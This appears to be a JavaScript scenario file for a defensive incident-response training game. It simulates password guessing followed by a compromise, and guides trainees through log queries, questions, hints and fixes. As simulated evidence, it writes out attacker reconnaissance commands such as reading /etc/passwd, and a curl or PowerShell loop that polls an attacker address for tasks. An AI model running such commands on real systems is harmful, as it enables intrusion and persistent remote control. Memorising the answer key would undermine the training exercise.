import { ask, query, commands, look, fixes } from './kit.js';

export default {
  id: 'password-guessing', name: 'Password guessing (brute force)', technique: 'T1110.001', level: 'Beginner',
  build(w) {
    const { server, victim: u, rng } = w;
    const ip = w.externalIp();
    let t = w.start();
    const start = t;
    const tries = rng.int(28, 55);
    for (let i = 0; i < tries; i++) w.auth((t += rng.int(2, 6)), { account: u.name, ip, ok: false });
    w.auth((t += 5), { account: u.name, ip, ok: true });
    const session = w.session(u.name, server.name, ip, t, { malicious: true });
    for (const cmd of w.pick(['whoami /all', 'net user', 'net localgroup administrators'], ['id', 'cat /etc/passwd', 'sudo -l'])) {
      w.proc((t += rng.int(8, 30)), server.name, u.name, cmd.split(' ')[0], cmd, w.pick('cmd.exe', 'bash'));
    }
    const pid = w.proc((t += 40), server.name, u.name, w.pick('powershell.exe', 'bash'),
      w.pick(`powershell.exe -WindowStyle Hidden -Command "while($true){ iwr http://${ip}:8080/task; Start-Sleep 60 }"`, `bash -c "while true; do curl -s http://${ip}:8080/task; sleep 60; done"`),
      w.pick('cmd.exe', 'bash'), { alive: true, malicious: true });
    w.connect(server.name, `${ip}:8080`, { pid });
    const fix = fixes(w);
    return {
      incident: { title: `Multiple failed logins on ${server.name}`, severity: 'Medium', host: server.name, start, rule: 'More than 10 failed logins against one host within 5 minutes' },
      severity: 'High',
      story: `An outside address (${ip}) guessed the password for ${u.name} on ${server.name}, signed in, looked around and left a process calling back to it.`,
      advice: `Require MFA, lock accounts after repeated failures and do not expose remote logins directly to the internet.`,
      questions: [
        ask.account(u.name), ask.ip(ip),
        ask.select('access', 'Did they get in?', ['Yes', 'No'], 'Yes', 'A login succeeded after the failures.'),
        ask.text('pid', 'PID of the malicious process', pid, `PID ${pid} was still calling the attacker.`),
      ],
      affected: [server.name],
      steps: [
        query('Look at the failed logins', 'Start with the evidence the rule fired on. "where" keeps only matching rows.', 'Read the Account, SourceIP and time columns. Are the failures seconds apart? Inside or outside the network?',
          'AuthLogs\n| where Result == "Failure"', 'AuthLogs', (r) => r.SourceIP === ip),
        query('Find the noisiest source', '"summarize count()" groups rows. A person mistyping fails a few times; a tool fails dozens of times.', 'Count the failures by source and account. Many failures on ONE account is password guessing.',
          'AuthLogs\n| where Result == "Failure"\n| summarize count() by SourceIP, Account\n| sort by count_ desc', 'AuthLogs', (r) => r.SourceIP === ip && r.count_ > 10),
        query('Did they get in?', 'The key question. Failures are noise; one success after them is a compromise.', 'Look for a success from the suspicious address.',
          `AuthLogs\n| where SourceIP == "${ip}" and Result == "Success"`, 'AuthLogs', (r) => r.SourceIP === ip && r.Result === 'Success'),
        look('accounts', 'Check the account', 'A staff, administrator or service account carry very different risk.', `Find ${u.name} and note the role and status.`),
        query('What did they run?', 'Attackers usually look around, then try to keep a foothold.', 'Check process activity for that account and note anything still calling the attacker.',
          `ProcessLogs\n| where Account == "${u.name}"`, 'ProcessLogs', (r) => r.PID === pid),
        commands('Check the live host', 'Logs show the past. The host shows what is still happening.', 'Look for open sessions and running processes.', server.name, w.pick('query user\nGet-Process', 'who\nps aux')),
      ],
      fixes: [fix.block(ip), fix.reset(u.name), fix.endSession(session, server.name), fix.kill(pid, server.name)],
      hints: [
        'Which log records logins, and how could you count failures by where they came from?',
        'Failures alone are not a compromise. Did that source ever succeed, and what happened next?',
        'Check every way they are still in: the source, the password, open sessions, running processes.',
      ],
    };
  },
};
